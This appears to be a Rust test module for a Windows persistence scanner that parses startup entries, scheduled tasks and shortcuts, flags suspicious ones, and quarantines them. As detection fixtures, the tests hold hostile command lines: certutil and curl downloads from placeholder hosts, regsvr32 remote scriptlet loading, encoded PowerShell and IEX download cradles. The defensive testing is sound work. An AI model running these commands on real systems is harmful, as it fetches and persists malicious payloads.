        let t = p(r"%windir%\system32\certutil -urlcache -f http://1.2.3.4/a.exe C:\Users\a\a.exe");
        assert_eq!(t.exe, r"C:\Windows\system32\certutil.exe");
        assert_eq!(t.note, Some("a file downloaded at every logon (certutil)"));
        // A wrapper keeps the program that goes online.
        let w = p(r"conhost.exe --headless certutil -urlcache -f http://1.2.3.4/a.exe C:\Users\a\a.exe");
        assert!(w.runner.as_deref().map_or(false, |r| r.ends_with("certutil.exe")), "{w:?}");
        // start with a title.
        assert_eq!(p(r#"cmd /c start "Updater" C:\x\evil.exe"#).payload.as_deref(), Some(r"C:\x\evil.exe"));
        assert_eq!(p(r#"cmd /c start /min "" C:\x\evil.exe"#).payload.as_deref(), Some(r"C:\x\evil.exe"));
        // curl without a scheme.
        assert_eq!(p(r"curl -o C:\Users\a\x.exe evil.example/x.exe").fetch.as_deref(), Some("evil.example"));
        // Ordinary entries are unchanged.
        assert_eq!(p(r"C:\Program Files\Vendor App\svc.exe -x").exe, r"C:\Program Files\Vendor App\svc.exe");
    }

    #[test]
    fn dash_lookalike_switches_are_parsed() {
        // En-dash, em-dash and horizontal bar: Windows tools take them as '-'.
        for d in ['\u{2013}', '\u{2014}', '\u{2015}'] {
            let t = p(&format!(r"certutil.exe {d}urlcache {d}f http://203.0.113.7/a.exe C:\Users\a\a.exe"));
            assert_eq!(t.note, Some("a file downloaded at every logon (certutil)"), "{d}: {t:?}");
            assert_eq!(t.payload.as_deref(), Some(r"C:\Users\a\a.exe"), "{d}");
            assert_eq!(p(&format!(r"certutil {d}decode C:\Users\a\x.txt C:\Users\a\x.exe")).payload.as_deref(),
                       Some(r"C:\Users\a\x.exe"), "{d}");
            // A full path with no extension: the switch still marks the end of the program.
            let u = p(&format!(r"%windir%\system32\certutil {d}urlcache {d}f http://1.2.3.4/a.exe C:\Users\a\a.exe"));
            assert_eq!(u.exe, r"C:\Windows\system32\certutil.exe", "{d}");
            assert_eq!(u.note, Some("a file downloaded at every logon (certutil)"), "{d}");
            let w = p(&format!(r#"cmd /c "certutil {d}urlcache {d}f http://203.0.113.7/a.exe C:\Users\a\a.exe""#));
            assert_eq!(w.fetch.as_deref(), Some("203.0.113.7"), "{d}: {w:?}");
            assert_eq!(p(&format!("powershell {d}enc SQBFAFgA")).note, Some("an encoded PowerShell command"), "{d}");
        }
        // Non-ASCII across the "\SystemRoot\" prefix length (byte 12) must not panic.
        assert_eq!(p(r"C:\Users\Zoë\x.exe").exe, r"C:\Users\Zoë\x.exe");
        // Only at switch position: a dash inside a path is the path's own.
        assert_eq!(p("rundll32.exe \"C:\\Users\\a\\Dev\u{2013}tools\\x.dll\",Run").payload.as_deref(),
                   Some("C:\\Users\\a\\Dev\u{2013}tools\\x.dll"));
    }

    #[test]
    fn second_audit_p1_gaps_are_parsed() {
        // #1: cmd /c <wrapper> keeps the inner program's payload, not just the wrapper.
        let r = p(r"cmd /c rundll32 C:\Users\Public\e.dll,Run");
        assert_eq!(r.payload.as_deref(), Some(r"C:\Users\Public\e.dll"), "cmd must not collapse to rundll32: {r:?}");
        assert!(r.runner.as_deref().map_or(false, |x| x.ends_with("rundll32.exe")), "{r:?}");
        assert_eq!(p(r"cmd /c wscript C:\Users\a\x.vbs").payload.as_deref(), Some(r"C:\Users\a\x.vbs"));

        // #5: a harmless first stage can't hide the download in a later stage.
        let c = p(r"cmd /c rem & certutil -urlcache -f http://203.0.113.7/a.exe C:\Users\a\a.exe");
        assert_eq!(c.fetch.as_deref(), Some("203.0.113.7"), "the certutil stage is kept: {c:?}");
        assert!(p(r"cmd /c echo hi && powershell -enc SQBFAFgA").note.is_some(), "stage after && is parsed");

        // #5: rundll32 proxy-run exports run the NEXT argument; a bare DLL gets a full path.
        assert_eq!(p(r"rundll32 url.dll,FileProtocolHandler C:\Users\Public\e.exe").payload.as_deref(),
                   Some(r"C:\Users\Public\e.exe"), "the proxied program, not url.dll");
        assert_eq!(p(r"rundll32 shell32.dll,Control_RunDLL C:\x\e.cpl").payload.as_deref(), Some(r"C:\x\e.cpl"));
        assert_eq!(p(r"rundll32 zipfldr.dll,RouteTheCall").payload.as_deref(), Some(r"C:\Windows\System32\zipfldr.dll"),
                   "a bare DLL with no proxy target is resolved to a full path");

        // #13: regsvr32 -i: and a UNC script; PowerShell switch prefixes and a positional command.
        assert_eq!(p(r"regsvr32 -s -i:https://example.test/f.sct scrobj.dll").note, Some("a script fetched from the internet (regsvr32)"));
        assert_eq!(p(r"regsvr32 /s /i:\\host\share\x.sct scrobj.dll").note, Some("a script fetched from the internet (regsvr32)"));
        assert_eq!(p("powershell -nop -enco SQBFAFgA").note, Some("an encoded PowerShell command"));
        assert_eq!(p("powershell -wi hidden -nop whatever").note, Some("a hidden PowerShell window"));
        assert_eq!(p("powershell IEX(New-Object Net.WebClient)").note, Some("an inline PowerShell command"), "positional command");
        assert_eq!(p(r"powershell -File C:\Users\a\u.ps1").payload.as_deref(), Some(r"C:\Users\a\u.ps1"));

        // #19: a pathologically nested wrapper stops instead of overflowing the stack.
        let bomb = "cmd /c ".repeat(50) + "certutil -urlcache -f http://1.2.3.4/a.exe a.exe";
        let _ = p(&bomb); // must return, not abort
        let deep: String = std::iter::repeat("cmd /c ").take(20).collect();
        assert_eq!(p(&deep).note, Some("nested too deep"));

        // #20: msiexec /z (DllUnregisterServer), explorer /root,PATH, curl IP:port.
        assert_eq!(p(r"msiexec /z C:\Users\a\e.dll").payload.as_deref(), Some(r"C:\Users\a\e.dll"));
        assert_eq!(p(r"explorer.exe /root,C:\x\e.exe").payload.as_deref(), Some(r"C:\x\e.exe"));
        assert_eq!(p(r"curl 1.2.3.4:8080/a.exe -o C:\Users\a\a.exe").fetch.as_deref(), Some("1.2.3.4"));
    }

    #[test]
    fn second_audit_reader_reads_every_exec() {
        // #14: a task with two actions — the payload is the second, not the first.
        let xml = r#"<Task><Actions>
            <Exec><Command>C:\Windows\System32\cmd.exe</Command><Arguments>/c echo hi</Arguments></Exec>
            <Exec><Command>powershell.exe</Command><Arguments>-enc SQBFAFgA</Arguments></Exec>
        </Actions></Task>"#;
        let cmds = task_commands(xml);
        assert_eq!(cmds.len(), 2, "both actions are read: {cmds:?}");
        assert!(cmds[1].contains("powershell"), "{cmds:?}");
        assert_eq!(p(&cmds[1]).note, Some("an encoded PowerShell command"));
    }

    #[test]
    fn tokens_honour_quotes() {
        assert_eq!(tokens(r#"a "b c" d"#), vec!["a", "b c", "d"]);
        assert_eq!(tokens(r#""" x"#), vec!["", "x"]);
    }

    fn facts(signed: Option<bool>, class: PathClass) -> FileFacts { FileFacts { signed, class: Some(class), ..Default::default() } }

    #[test]
    fn signed_installed_programs_are_not_interesting() {
        let t = p(r#""C:\Program Files\SteelSeries\GG\SteelSeriesGG.exe" -auto=true"#);
        assert!(interesting(&t, &facts(Some(true), PathClass::ProgramFiles), None).is_empty());
        let u = p(r#""C:\Users\a\AppData\Local\Programs\app\app.exe""#);
        // A per-user install can be rewritten by anything you run: a signed one
        // is noted while it is new here, and quiet once it is long known.
        let mut per_user = facts(Some(true), PathClass::UserPrograms);
        assert_eq!(interesting(&u, &per_user, None), vec!["it lives in a per-user install folder".to_string()]);
        per_user.established = true;
        assert!(interesting(&u, &per_user, None).is_empty());
        // Defender's service moves inside ProgramData with each platform update: signed and long known.
        let d = p(r#""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2-0\MsMpEng.exe""#);
        let mut known = facts(Some(true), PathClass::ProgramData);
        known.established = true;
        assert!(interesting(&d, &known, None).is_empty());
        // …but a signed program newly dropped in AppData still counts.
        assert!(!interesting(&d, &facts(Some(true), PathClass::UserAppData), None).is_empty());
    }

    #[test]
    fn unsigned_user_folder_and_script_payloads_are_interesting() {
        let t = p(r"C:\Users\a\AppData\Roaming\svc\updater32.exe");
        let why = interesting(&t, &facts(Some(false), PathClass::UserAppData), None);
        assert!(why.contains(&"unsigned".to_string()) && why.iter().any(|w| w.starts_with("it lives in")), "{why:?}");
        let s = p(r#"wscript.exe "%APPDATA%\svc\run.vbs""#);
        let why = interesting(&s, &facts(Some(true), PathClass::System), Some(&facts(None, PathClass::UserAppData)));
        assert_eq!(why, vec!["it makes wscript.exe run run.vbs from an app-data folder".to_string()]);
        let e = p("powershell.exe -enc AAAA");
        assert_eq!(interesting(&e, &facts(Some(true), PathClass::System), None), vec!["it runs an encoded PowerShell command".to_string()]);
        let mut imp = facts(Some(true), PathClass::ProgramFiles);
        imp.impostor = true;
        assert!(!interesting(&t, &imp, None).is_empty());
    }

    fn e(loc: Location, name: &str, data: &str) -> Entry { Entry { loc, name: name.into(), data: data.into(), reg_type: 1, file: None, dll: None } }

    #[cfg(windows)]
    #[test]
    fn registry_values_are_removed_only_when_unchanged_and_restored_with_their_type() {
        win::test_key_roundtrip();
    }

    #[test]
    fn startup_files_are_quarantined_and_restored() {
        let dir = std::env::temp_dir().join(format!("ts_startup_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("Startup")).unwrap();
        let f = dir.join("Startup").join("x.lnk");
        fs::write(&f, b"lnk").unwrap();
        let entry = Entry { loc: Location::StartupUser, name: "x.lnk".into(), data: "\"x.exe\"".into(), reg_type: 0,
                            file: Some(f.to_string_lossy().to_string()), dll: None };
        let moved = remove_entry(&entry, &dir.join("quarantine")).unwrap().unwrap();
        assert!(!f.exists() && Path::new(&moved).exists());
        restore_entry(&entry, Some(&moved)).unwrap();
        assert!(f.exists() && !Path::new(&moved).exists());
        let svc = Entry { loc: Location::Service, ..entry.clone() };
        assert!(remove_entry(&svc, &dir).is_err(), "services aren't removed from here");
        let _ = fs::remove_dir_all(&dir);
    }

    /// §0.3 survey: every startup entry on this machine, parsed, and what the
    /// rule thinks of its target (facts from the file system only).
    #[cfg(windows)]
    #[test]
    #[ignore]
    fn live_survey_prints() {
        let s = win::read_all();
        println!("view {} \u{2014} {} entries", s.view, s.entries.len());
        let sys = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let drive = crate::core::identity::system_drive();
        for e in s.entries.iter().filter(|e| e.loc != Location::Service) {
            let t = parse_command(&e.data, &sys, |n| std::env::var(n).ok());
            let class = crate::core::identity::classify_path(&t.exe, &drive);
            println!("{:<14} {:<40} exe={} [{}] payload={:?} note={:?}", format!("{:?}", e.loc), e.name.chars().take(40).collect::<String>(),
                     t.exe, class.tag(), t.payload, (t.note, &t.fetch));
        }
        let svcs: Vec<&Entry> = s.entries.iter().filter(|e| e.loc == Location::Service).collect();
        let odd: Vec<&&Entry> = svcs.iter().filter(|e| {
            let t = parse_command(&e.data, &sys, |n| std::env::var(n).ok());
            crate::core::identity::classify_path(&t.exe, &drive).user_writable()
                || e.dll.as_deref().map_or(false, |d| crate::core::identity::classify_path(d, &drive).user_writable())
        }).collect();
        println!("{} services, {} with a program or ServiceDll in a user-writable folder:", svcs.len(), odd.len());
        for e in odd { println!("  {} = {}", e.name, e.data); }
    }

    #[test]
    fn the_baseline_learns_first_then_reports_new_and_changed() {
        let dir = std::env::temp_dir().join(format!("ts_persist_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let mut b = Baseline::new(&dir);
        let v1 = vec![e(Location::RunUser, "A", "a.exe"), e(Location::Service, "Svc", "svc.exe")];
        assert!(b.apply(&v1, 0).is_empty(), "first run learns silently");
        let v2 = vec![e(Location::RunUser, "A", "a2.exe"), e(Location::Service, "Svc", "svc.exe"), e(Location::StartupUser, "x.lnk", "x.exe")];
        let fresh = b.apply(&v2, 0);
        assert_eq!(fresh.iter().map(|x| x.name.as_str()).collect::<Vec<_>>(), vec!["A", "x.lnk"], "changed + new");
        // Restarted as Administrator: tasks become visible — learned, not reported.
        let mut v3 = v2.clone();
        v3.push(e(Location::Task, r"\Microsoft\Windows\X", "x.exe"));
        assert!(b.apply(&v3, 1).is_empty());
        // Back unelevated: the task stays in the baseline (not "removed").
        assert!(b.apply(&v2, 0).is_empty());
        let mut v4 = v3.clone();
        v4.push(e(Location::Task, r"\Evil", "evil.exe"));
        assert_eq!(b.apply(&v4, 1).len(), 1, "a task that is new at the same view is reported");
        // Persisted.
        let b2 = Baseline::new(&dir);
        assert!(b2.existed && b2.len() == 5);
        let _ = fs::remove_dir_all(&dir);
    }

    /// Round 2, N2: after the reader could see more (every task action, long
    /// Run values and ImagePaths, values too long to read), an existing
    /// baseline learns those silently once; a genuinely new entry still counts.
    #[test]
    fn newly_readable_entries_are_learned_once_after_the_upgrade() {
        let dir = std::env::temp_dir().join(format!("ts_persist_fmt_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        // A baseline written before the format was recorded (format 0), elevated view.
        fs::write(dir.join("persistence.json"),
            r#"{"entries":{"Task|\\updater":"u.exe","RunUser|a":"a.exe"},"view":1}"#).unwrap();
        let mut b = Baseline::new(&dir);
        let long = format!("powershell -enc {}", "A".repeat(5000));
        let long_svc = format!("cmd /c {} [ServiceDll x.dll]", "B".repeat(2100));
        let now = vec![
            e(Location::Task, r"\Updater", "u.exe"),
            e(Location::Task, r"\Updater #2", "second.exe"),   // second action, now readable
            e(Location::RunUser, "A", "a.exe"),
            e(Location::RunUser, "Long", &long),               // over 4 095 characters
            e(Location::Service, "LongSvc", &long_svc),        // ImagePath over 2 047
            e(Location::RunUser, "Huge", TOO_LONG),            // over 1 MB
            e(Location::RunUser, "New", "new.exe"),            // genuinely new
        ];
        let fresh = b.apply(&now, 1);
        assert_eq!(fresh.iter().map(|x| x.name.as_str()).collect::<Vec<_>>(), vec!["New"]);
        // Once: a later new second action is reported.
        let mut later = now.clone();
        later.push(e(Location::Task, r"\Other #2", "evil.exe"));
        assert_eq!(b.apply(&later, 1).iter().map(|x| x.name.as_str()).collect::<Vec<_>>(), vec![r"\Other #2"]);
        assert!(Baseline::new(&dir).file.format == BASELINE_FORMAT, "persisted");
        let _ = fs::remove_dir_all(&dir);
    }

    /// Round 3, R4: an unelevated run (no tasks read) doesn't mark the new
    /// format learned; the next elevated run still learns the "#2" actions.
    #[test]
    fn an_unelevated_run_doesnt_mark_the_new_format_learned() {
        let dir = std::env::temp_dir().join(format!("ts_persist_fmt_view_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("persistence.json"),
            r#"{"entries":{"Task|\\updater":"u.exe","RunUser|a":"a.exe"},"view":1}"#).unwrap();
        let mut b = Baseline::new(&dir);
        assert!(b.apply(&[e(Location::RunUser, "A", "a.exe")], 0).is_empty(), "unelevated: tasks carried over");
        assert!(b.file.format < BASELINE_FORMAT, "not learned from a narrower view");
        let elevated = vec![e(Location::RunUser, "A", "a.exe"), e(Location::Task, r"\Updater", "u.exe"),
                            e(Location::Task, r"\Updater #2", "second.exe")];
        assert!(b.apply(&elevated, 1).is_empty(), "the second action, readable only now, is learned silently");
        assert_eq!(b.file.format, BASELINE_FORMAT);
        let _ = fs::remove_dir_all(&dir);
    }

    /// Round 2, N2: a value too long to read gets its own reason and is not
    /// parsed as a program called "…".
    #[test]
    fn a_value_too_long_to_read_has_its_own_reason() {
        let huge = e(Location::RunUser, "Huge", TOO_LONG);
        assert_eq!(too_long_note(&huge).as_deref(),
            Some(format!("Huge: a startup value too long to read ({})", Location::RunUser.label()).as_str()));
        assert!(too_long_note(&e(Location::RunUser, "A", "a.exe")).is_none());
    }

    #[test]
    fn env_expansion_is_literal_where_unknown() {
        assert_eq!(expand_env("100% sure", env), "100% sure");
        assert_eq!(expand_env("%windir%\\x", env), r"C:\Windows\x");
        assert_eq!(expand_env("a%b", env), "a%b");
    }

    /// A minimal shortcut built per MS-SHLLINK: header, LinkInfo (header 0x1C,
    /// ANSI local base path), and a Unicode ARGUMENTS string.
    fn build_lnk(target: &str, args: &str) -> Vec<u8> {
        let mut b = vec![0u8; 0x4C];
        b[0..4].copy_from_slice(&0x4Cu32.to_le_bytes());
        let flags: u32 = 0x2 | 0x20 | 0x80; // HasLinkInfo | HasArguments | IsUnicode
        b[0x14..0x18].copy_from_slice(&flags.to_le_bytes());
        let path = format!("{}\0", target);
        let li_header = 0x1C;
        let li_size = li_header + path.len() + 1; // + empty suffix
        let mut li = vec![0u8; li_header];
        li[0..4].copy_from_slice(&(li_size as u32).to_le_bytes());
        li[4..8].copy_from_slice(&(li_header as u32).to_le_bytes());
        li[8..12].copy_from_slice(&1u32.to_le_bytes()); // VolumeIDAndLocalBasePath
        li[0x10..0x14].copy_from_slice(&(li_header as u32).to_le_bytes()); // LocalBasePathOffset
        li[0x18..0x1C].copy_from_slice(&((li_header + path.len()) as u32).to_le_bytes()); // CommonPathSuffixOffset
        li.extend_from_slice(path.as_bytes());
        li.push(0);
        b.extend_from_slice(&li);
        let units: Vec<u16> = args.encode_utf16().collect();
        b.extend_from_slice(&(units.len() as u16).to_le_bytes());
        for u in units { b.extend_from_slice(&u.to_le_bytes()); }
        b
    }

    #[test]
    fn shortcuts_resolve_to_their_target_and_arguments() {
        let lnk = build_lnk(r"C:\Users\a\AppData\Roaming\svc\run.exe", "--quiet");
        assert_eq!(lnk_target(&lnk), Some((r"C:\Users\a\AppData\Roaming\svc\run.exe".into(), "--quiet".into())));
        assert_eq!(lnk_target(b"not a shortcut"), None);
        assert_eq!(lnk_target(&lnk[..0x50]), None, "truncated");
        let mut no_info = lnk.clone();
        no_info[0x14..0x18].copy_from_slice(&0x80u32.to_le_bytes());
        assert_eq!(lnk_target(&no_info), None, "no LinkInfo: not guessed");
    }

    #[test]
    fn task_xml_gives_command_and_arguments() {
        let xml = r#"<Task><Actions Context="Author"><Exec><Command>C:\Program Files\App\up.exe</Command><Arguments>/c &quot;x&quot;</Arguments></Exec></Actions></Task>"#;
        assert_eq!(task_command(xml).as_deref(), Some(r#""C:\Program Files\App\up.exe" /c "x""#));
        assert_eq!(task_command("<Task><Actions><ComHandler/></Actions></Task>"), None);
    }

    #[test]
    fn locations_know_their_technique_and_removability() {
        assert_eq!(Location::Service.technique(), "T1543.003");
        assert_eq!(Location::Task.technique(), "T1053.005");
        assert_eq!(Location::RunUser.technique(), "T1547.001");
        assert!(Location::RunUser.removable() && !Location::Service.removable());
        assert!(Location::StartupAll.machine_wide() && !Location::StartupUser.machine_wide());
    }
}
